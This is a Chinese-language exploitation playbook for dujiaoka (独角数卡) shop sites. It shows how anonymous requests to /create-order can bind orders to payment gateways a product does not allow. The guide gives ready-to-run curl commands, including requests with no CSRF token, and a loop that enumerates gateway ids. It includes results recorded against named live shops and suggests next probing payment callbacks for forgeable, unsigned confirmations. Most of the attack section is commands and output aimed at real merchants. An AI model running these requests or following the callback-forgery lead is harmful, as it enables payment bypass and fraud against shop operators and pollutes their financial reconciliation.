# 独角数卡 dujiaoka：create-order 的 payway 无通道白名单 / 无商品归属校验

## 0. 适用面 / 前置条件
- 目标为 dujiaoka（独角数卡，Laravel）自动发卡站：有 `/buy/{gid}` 商品页、`/create-order` 下单接口、
  `/bill/{order_sn}` 账单页、`/detail-order-sn/{order_sn}` 订单详情、`/pay/{order_sn}/{payway}` 支付路由。
- 无需登录账号。`_token` 视站点版本而定：部分站点校验 CSRF（需同一 jar 取 token），
  部分站点（如实测的 faka88.shop）**完全不校验 _token**，零 Cookie 即可建单（见 kb `dujiaoka-create-order-no-csrf-token-anonymous-order-create`）。
- 目标商品处于上架/可购买状态（下架商品会在下单阶段被拒，是常见假阴性来源）。
- `payway` 是支付通道 id，**由客户端表单携带**——这是本缺陷的核心观察点。请求体通常还需要
  `gid`（部分模板额外要 `id`）、`by_amount`、`email`。

## 1. 基线：读商品页实际开放的支付方式（必须先做）
```bash
GID=26; BASE=https://<目标域名>
curl -sk -c jar.txt "$BASE/buy/$GID" -o buy.html
grep -oE 'name="_token" value="[^"]+"' buy.html          # 有则记下，无则说明该站不校验 CSRF
grep -oE 'name="(gid|id|payway|by_amount)" value="[^"]+"' buy.html
grep -oE 'data-id="[0-9]+"[^>]*>[^<]*' buy.html | head    # 支付方式区的可选通道
```
典型页面只有**一个**隐藏域，例如：
```
<input type="hidden" name="payway" value="23">   # 23 = Epusdt
```
支付方式区也只有 `data-id=23「Epusdt网关支付」`。**这个 23 就是「该商品被允许的通道」的基线**，
任何 302 后能在 /bill 上显示成别的网关，就是越权绑定。

## 2. 利用 A：塞「商品未开放、但站点已配置」的网关（本层最有价值）
```bash
# 零 Cookie、零 _token（faka88.shop 实测）
curl -sk -D - -o /dev/null -X POST "$BASE/create-order" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/128.0.0.0 Safari/537.36' \
  --data 'gid=26&id=26&email=pw1.12345@mailinator.com&by_amount=1&payway=1'
#   判据：HTTP/2 302，Location: https://<目标>/bill/<SN>?id=26（响应体同时有 meta refresh）
curl -sk "$BASE/bill/<SN>" | grep -oE '支付方式：?</?[^<]*'   # 或直接看页面「支付方式：xxx」
#   判据：200 且显示「支付方式：支付宝当面付」← 商品页只允许 Epusdt(23)，绑定成功即缺陷成立
```
有 CSRF 的站点（如 appleid5）把 `_token=<TOKEN>` 加进 body，并保持 `-b jar -c jar` 同一会话。

## 3. 利用 B：塞非法/未配置通道值（订单卡死，作强差分对照）
```bash
curl -sk -b jar.txt -c jar.txt -e "$BASE/buy/$GID" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data "_token=<TOKEN>&gid=$GID&by_amount=1&email=<测试邮箱>&search_pwd=&payway=99999" \
  "$BASE/create-order" -D - -o /dev/null
#   判据：302 + meta refresh 到 /bill/<SN>（服务端未拒绝）
curl -sk -b jar.txt "$BASE/detail-order-sn/<SN>"        # 200，支付方式：(空)
curl -sk -b jar.txt -o /dev/null -w '%{http_code}\n' "$BASE/bill/<SN>"          # 500（Laravel 异常页）
curl -sk -b jar.txt -o /dev/null -w '%{http_code}\n' "$BASE/pay/<SN>/99999"     # 404
```

## 4. 网关枚举（确定「能绑多少、绑到哪些」）
对 `payway=1..N`（N 取 25~30 足够，通道 id 一般连续）逐个建单并读 /bill：
```bash
for i in $(seq 1 25); do
  loc=$(curl -sk -o /dev/null -w '%{redirect_url}' -X POST "$BASE/create-order" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data "gid=$GID&id=$GID&email=pw$i.$RANDOM@mailinator.com&by_amount=1&payway=$i")
  sn=${loc##*/}; sn=${sn%%\?*}
  [ -z "$sn" ] && { echo "$i: 建单失败"; continue; }
  code=$(curl -sk -o /tmp/b_$i.html -w '%{http_code}' "$BASE/bill/$sn")
  echo "$i: $code $(grep -oE '支付方式[：: ]*[^<]{0,28}' /tmp/b_$i.html | head -1)"
done
```
实测（faka88.shop，商品 26）通道-map：
| payway | 绑定到的网关 | /bill |
|---|---|---|
| 1 | 支付宝当面付 | 200 |
| 2 | 支付宝PC | 200 |
| 3/4/5 | 码支付 QQ / 支付宝 / 微信 | 200 |
| 6/7 | Paysapi 支付宝 / 微信 | 200 |
| 8 | 微信扫码 | 200 |
| 11 | Payjs 微信扫码 | 200 |
| 14/15/16 | 易支付 支付宝 / 微信 / QQ钱包 | 200 |
| 17 | PayPal | 200 |
| 19/20 | V免签 支付宝 / 微信 | 200 |
| 21 | Stripe[微信支付宝] | 200 |
| 22 | Coinbase[加密货币] | 200 |
| 23 | Epusdt（商品页默认） | 200 |
| 9/10/12/13/18/24/25 | 未配置 | 500 |

判读：**/bill 200 且支付方式名 ≠ 商品页基线 → 越权绑定成立**；/bill 500 → 该通道未配置（不是打偏，
只是这一格没网关，继续枚举下一格）。

## 5. 阴性对照（缺了结论不成立）
用商品页的默认 payway（faka88=23，appleid5=14）走同一流程：/bill 与 /detail-order-sn 均 200、
支付方式有值。只有「默认通道 200 / 非默认已配置通道 200-但名字不同 / 非法通道 500+404」这组三分差分成立，
才能排除「全站账单页都 500」的中间件/模板故障。

## 6. 影响与后续利用方向
- 绕过站点/商品级支付策略：管理层以为某商品只开一个冷门通道，实际任意匿名用户可把订单挂到
  PayPal / Stripe / Coinbase / 易支付 / 码支付 / Paysapi / Payjs / V免签。
- 选「最弱校验」的网关做支付绕过：优先盯 USDT 类（Epusdt）与易支付/码支付系，继续查
  `/pay/{order_sn}/{payway}` 回调是否只校验订单号+金额而不验签（伪造回调入账）。
- 订单/对账污染：大批量非预期通道订单会打乱财务对账与库存锁定逻辑。
- 不要把本条当成「0 元购」；它只证明**支付方式完全由客户端参数决定、且无商品归属校验**。

## 7. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 419 / CSRF token mismatch | `_token` 与 cookie 不是同一会话，必须 `-b/-c` 同一 jar（仅限校验 CSRF 的站点） |
| 302 回到 /buy 或提示「支付方式错误」 | 该版本/插件做了 payway 白名单或商品归属校验，本缺陷不成立 |
| 所有 payway 都 302 建单但 /bill 全 500 | 站点只配置了一个网关，或网关配置整体失效 → 换已确认启用的值做对照 |
| 下单被拒、提示商品不存在 | gid 下架或不存在；注意部分模板 `gid` 与 `id` 需同时携带 |
| 状态码/回包体积异常、出现代理页 | 走了 HTTP 代理或 CDN 边缘，直连或加 `--noproxy '*'` |
| 建单后 /bill 显示的还是默认通道 | 服务端在下单时按商品配置覆写了 payway（即校验存在），本漏洞不成立 |

## 8. 指纹
- 建单成功 = 302 + 响应体 `<meta http-equiv="refresh" content="0;url='.../bill/<16位大写订单号>'">`
- 账单页 500 = Laravel 异常页（size 约 1.5KB）；`/pay/<sn>/<非法payway>` = 404（size 约 1.5KB）
- 商品页支付区为 `<div class="payment-item" data-id="NN">`，隐藏域 `name="payway" value="NN"`